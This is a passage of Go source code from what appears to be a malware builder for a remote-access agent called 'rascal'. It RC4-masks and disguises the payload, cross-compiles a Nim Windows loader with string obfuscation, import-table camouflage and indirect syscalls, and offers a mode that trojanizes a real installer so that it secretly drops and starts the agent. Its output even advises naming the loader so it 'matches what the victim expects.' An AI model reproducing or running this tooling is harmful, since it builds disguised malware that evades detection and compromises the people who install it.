		installerArtifact, err = loaderpack.Encode(instBytes, []byte(key), loaderpack.DisguiseRaw)
		if err != nil {
			return fmt.Errorf("loaderpack encode installer: %w", err)
		}
		// A wrapper must be a single self-contained artifact that looks like the
		// installer — the rascal is always embedded here. Sidecar + wrap is
		// contradictory; honor the wrap intent and warn (warnings-not-refusals).
		if cfg.LoaderSidecar {
			fmt.Fprintln(os.Stderr, "[!] --loader-sidecar ignored with --installer-mode wrap: the rascal is embedded so the wrapper is a single installer-looking artifact.")
			cfg.LoaderSidecar = false
		}
		fmt.Println("[!] INSTALLER WRAPPER MODE (scope-gated, blueprint C1):")
		fmt.Printf("      Embedding operator-supplied installer %q (%d bytes) → dropped as %q.\n", cfg.InstallerBinary, len(instBytes), installerDropName)
		fmt.Println("      The loader will run this REAL installer AND drop+start the rascal.")
		fmt.Println("      You are responsible for authorization to redistribute/trojanize this installer.")
	}

	// Step A: build the stageless rascal into the workspace. It survives until the
	// caller's deferred tmpDir cleanup — we read it back in Step B before returning.
	fmt.Println("[*] Building rascal payload for the loader...")
	rascalBin := filepath.Join(tmpDir, "rascal-payload.bin")
	elapsed, err := compileGo(cfg, gobin, root, tmpDir, ldflags, rascalBin)
	if err != nil {
		return err
	}

	// Step B: RC4-mask + disguise-wrap the rascal (pkg/loaderpack). RC4 is
	// obfuscation, not confidentiality — the key ships in the loader.
	payload, err := os.ReadFile(rascalBin)
	if err != nil {
		return fmt.Errorf("read built rascal: %w", err)
	}
	artifact, err := loaderpack.Encode(payload, []byte(key), prof.Disguise)
	if err != nil {
		return fmt.Errorf("loaderpack encode: %w", err)
	}

	// disguiseHint (rd_loader.nim -d:disguiseHint). Baked for BOTH embed and
	// sidecar delivery so the loader never has to infer the disguise from the
	// on-disk filename — which lets --loader-data-name rename the blob freely.
	hint := "raw"
	switch prof.Disguise {
	case loaderpack.DisguiseIPv4List:
		hint = "ipv4"
	case loaderpack.DisguiseJSON:
		hint = "json"
	}

	// The dropped rascal-image name and the on-disk blob filename default to the
	// disguise profile but can be overridden independently (--loader-proc-name /
	// --loader-data-name) so the operator can tailor the cover without editing
	// pkg/loaderpack or switching profiles.
	procName := prof.ProcName
	if cfg.LoaderProcName != "" {
		procName = cfg.LoaderProcName
	}
	dataName := prof.DataName
	if cfg.LoaderDataName != "" {
		dataName = cfg.LoaderDataName
	}

	// Step C: assemble the nim invocation, mirroring loader/nim/build.sh do_windows.
	nimArgs := []string{"c",
		"--hints:off", "--warnings:off", "-d:release", "--opt:size",
		"--cpu:amd64", "--os:windows",
		"--cc:gcc", "--gcc.exe:" + mingw, "--gcc.linkerexe:" + mingw,
		"-d:strip", "--passL:-s", "--passL:-mwindows",
		"-d:rc4key:" + key,
		"-d:procName:" + procName,
		"-d:disguiseHint:" + hint,
	}
	if cfg.RascalDropDir != "" {
		nimArgs = append(nimArgs, "-d:rascalDropDir:"+cfg.RascalDropDir)
	}

	// ML-metadata / syscall hardening. Opt-in; omitting all leaves the build
	// byte-identical to before. Report each so the operator sees what shaped the
	// artifact (and the honest scope — see the RestGaps note printed at the end).
	if cfg.LoaderStrObf {
		nimArgs = append(nimArgs, "-d:strobf")
		fmt.Println("[*] Loader: compile-time string obfuscation (-d:strobf) — no plaintext literals in .rdata")
	}
	if cfg.LoaderCamouflage {
		mask := cfg.LoaderCamouflageMask
		if mask == 0 {
			mask = randomCamouflageMask() // fresh per build → IAT is not a stable signature
		}
		nimArgs = append(nimArgs, "-d:camouflage", fmt.Sprintf("-d:camouflageMask:%d", mask))
		fmt.Printf("[*] Loader: IAT camouflage (-d:camouflage mask=0x%X) — benign imports across up to 5 DLLs\n", mask)
	}
	if cfg.LoaderIndirectSyscalls {
		nimArgs = append(nimArgs, "-d:indirectSyscalls")
		fmt.Println("[*] Loader: indirect syscalls (-d:indirectSyscalls) — sleep-mask Virtual* via ntdll gadget (COMPILE-VERIFIED ONLY)")
	}

	var sidecarPath string
	if cfg.LoaderSidecar {
		// Ship the disguised blob next to the loader; at runtime the loader reads it
		// from argv[1]. The disguise is baked (-d:disguiseHint), not inferred from
		// the name, so dataName is the on-disk camouflage and may be anything.
		sidecarPath = filepath.Join(filepath.Dir(loaderOut), dataName)
		if err := os.WriteFile(sidecarPath, artifact, 0o644); err != nil {
			return fmt.Errorf("write sidecar payload: %w", err)
		}
	} else {
		// Embed the disguised blob into the loader PE (single self-contained
		// artifact) via -d:embed:<path> (staticRead) + -d:disguiseHint.
		embedPath := filepath.Join(tmpDir, dataName)
		if err := os.WriteFile(embedPath, artifact, 0o644); err != nil {
			return fmt.Errorf("write embed payload: %w", err)
		}
		// -d:disguiseHint is already in the base args (baked for both delivery modes).
		nimArgs = append(nimArgs, "-d:embed:"+embedPath)
	}

	// Wrapper mode: embed the RC4-masked real installer via -d:installer (staticRead)
	// + -d:installerName (its dropped filename). The loader launches it around the
	// rascal (see rd_loader.nim). raw disguise → the loader recovers it with dRaw.
	// The launch knobs (args/window/wait/order/delay/gate) map to Nim defines.
	if wrap {
		installerPath := filepath.Join(tmpDir, "installer-payload.bin")
		if err := os.WriteFile(installerPath, installerArtifact, 0o644); err != nil {
			return fmt.Errorf("write installer payload: %w", err)
		}
		nimArgs = append(nimArgs, "-d:installer:"+installerPath, "-d:installerName:"+installerDropName)
		if cfg.InstallerArgs != "" {
			nimArgs = append(nimArgs, "-d:installerArgs:"+cfg.InstallerArgs)
		}
		if cfg.InstallerDropDir != "" {
			nimArgs = append(nimArgs, "-d:installerDropDir:"+cfg.InstallerDropDir)
		}
		if cfg.InstallerHidden {
			nimArgs = append(nimArgs, "-d:installerHidden")
		}
		if cfg.InstallerWait {
			nimArgs = append(nimArgs, "-d:installerWait")
		}
		if cfg.RascalFirst {
			nimArgs = append(nimArgs, "-d:rascalFirst")
		}
		if cfg.RascalDelayMs > 0 {
			nimArgs = append(nimArgs, fmt.Sprintf("-d:rascalDelayMs:%d", cfg.RascalDelayMs))
		}
		if cfg.RascalGate {
			nimArgs = append(nimArgs, "-d:rascalGate")
		}
	}

	nimArgs = append(nimArgs, "-o:"+loaderOut, "rd_loader.nim")

	fmt.Println("[*] Cross-compiling Nim loader (mingw)...")
	ncmd := exec.Command(nim, nimArgs...)
	ncmd.Dir = nimDir
	ncmd.Env = os.Environ()
	if out, err := ncmd.CombinedOutput(); err != nil {
		return fmt.Errorf("nim cross-compile failed: %w\n%s", err, out)
	}

	// Report.
	info, _ := os.Stat(loaderOut)
	var sizeMB float64
	if info != nil {
		sizeMB = float64(info.Size()) / (1024 * 1024)
	}
	fmt.Println()
	fmt.Printf("[✓] Nim loader ready  windows/amd64  %.1f MB  %.1fs\n", sizeMB, elapsed.Seconds())
	fmt.Printf("    Loader:   %s\n", cfg.OutputPath)
	fmt.Printf("    Disguise: %s (blob %q → dropped image %q, %s)\n", prof.Name, dataName, procName, prof.Disguise)
	if cfg.LoaderProcName != "" || cfg.LoaderDataName != "" {
		fmt.Printf("    Custom:   %s%s(overrides the %s profile defaults)\n",
			map[bool]string{true: fmt.Sprintf("image=%q ", cfg.LoaderProcName), false: ""}[cfg.LoaderProcName != ""],
			map[bool]string{true: fmt.Sprintf("blob=%q ", cfg.LoaderDataName), false: ""}[cfg.LoaderDataName != ""],
			prof.Name)
	}
	if cfg.LoaderSidecar {
		fmt.Printf("    Sidecar:  %s  (deliver ALONGSIDE the loader; pass its path on argv[1])\n", sidecarPath)
	} else {
		fmt.Println("    Payload:  embedded in the loader PE (single self-contained artifact)")
	}
	if cfg.RascalDropDir != "" {
		fmt.Printf("    DropDir:  rascal dropped to %s (instead of %%TEMP%%)\n", cfg.RascalDropDir)
	}
	if wrap {
		fmt.Printf("    Wrapper:  real installer %q embedded (%s window%s)\n",
			installerDropName,
			map[bool]string{true: "hidden", false: "visible"}[cfg.InstallerHidden],
			map[bool]string{true: ", waited-for", false: ""}[cfg.InstallerWait || cfg.RascalGate])
		if cfg.InstallerArgs != "" {
			fmt.Printf("    Args:     %s %s\n", installerDropName, cfg.InstallerArgs)
		}
		if cfg.InstallerDropDir != "" {
			fmt.Printf("    DropDir:  %s (instead of %%TEMP%%)\n", cfg.InstallerDropDir)
		}
		// Describe the launch order/gate so the operator knows the on-target behavior.
		order := "installer first, then rascal"
		if cfg.RascalFirst {
			order = "rascal first, then installer"
		}
		if cfg.RascalGate {
			order = "installer first; rascal starts ONLY if the installer exits 0"
		}
		if cfg.RascalDelayMs > 0 {
			order += fmt.Sprintf(" (+%dms rascal delay)", cfg.RascalDelayMs)
		}
		fmt.Printf("    Order:    %s\n", order)
		fmt.Printf("    HINT:     name the loader like the installer (e.g. --out %s) so the artifact matches what the victim expects.\n", installerDropName)
	}
	fmt.Println("    NOTE: RC4 here is obfuscation, not confidentiality — the key ships in the loader.")
	fmt.Println("          execViaTempProcess writes the recovered rascal to the temp dir before running it (P4 rest-gap).")
	if wrap {
		fmt.Println("          Wrapper rest-gap: no code-signing / Authenticode — SmartScreen/Gatekeeper will still flag an unsigned installer (blueprint C1).")
	}
	fmt.Println()
	return nil
}

// animateCompile shows an ASCII animation while the agent is compiling.
func animateCompile(goos, goarch string, done <-chan struct{}) {
	// Raccoon-themed compile animation
	frames := []string{
		"  🌲        compiling %s/%s",
		"  🌲🌿      compiling %s/%s",
		"  🌲🌿🌱    compiling %s/%s",
		"  🌿🌱🌲    compiling %s/%s",
		"  🌱🌲🌿    compiling %s/%s",
		"  🌲🌲🌿    compiling %s/%s",
		"  🌲🌿🌲    compiling %s/%s",
		"  🌿🌲🌲    compiling %s/%s",
	}

	i := 0
	ticker := time.NewTicker(200 * time.Millisecond)
	defer ticker.Stop()

	for {
		select {
		case <-done:
			// Clear the animation line.
			fmt.Print("\r\033[K")
			return
		case <-ticker.C:
			frame := fmt.Sprintf(frames[i%len(frames)], goos, goarch)
			fmt.Printf("\r\033[K%s", frame)
			i++
		}
	}
}

// prependEnvPath prepends dir to the PATH entry of env (or appends a PATH entry
// if none exists). Used for --garble so garble's own `go` invocation resolves to
// the embedded toolchain's bin dir first.
func prependEnvPath(env []string, dir string) []string {
	const key = "PATH="
	for i, e := range env {
		if strings.HasPrefix(e, key) {
			env[i] = key + dir + string(os.PathListSeparator) + e[len(key):]
			return env
		}
	}
	return append(env, key+dir)
}

// buildEnv constructs the environment variables for go build.
func buildEnv(goroot, goos, goarch, workdir string) []string {
	env := os.Environ()

	filtered := make([]string, 0, len(env))
	skip := map[string]bool{
		"GOROOT": true, "GOOS": true, "GOARCH": true,
		"CGO_ENABLED": true, "GOPATH": true, "GOFLAGS": true,
	}
	for _, e := range env {
		key := e
		for i, c := range e {
			if c == '=' {
				key = e[:i]
				break
			}
		}
		if !skip[key] {
			filtered = append(filtered, e)
		}
	}

	return append(filtered,
		"GOROOT="+goroot,
		"GOOS="+goos,
		"GOARCH="+goarch,
		"CGO_ENABLED=0",
		"GOPATH="+filepath.Join(workdir, ".gopath"),
		"GOFLAGS=",
	)
}
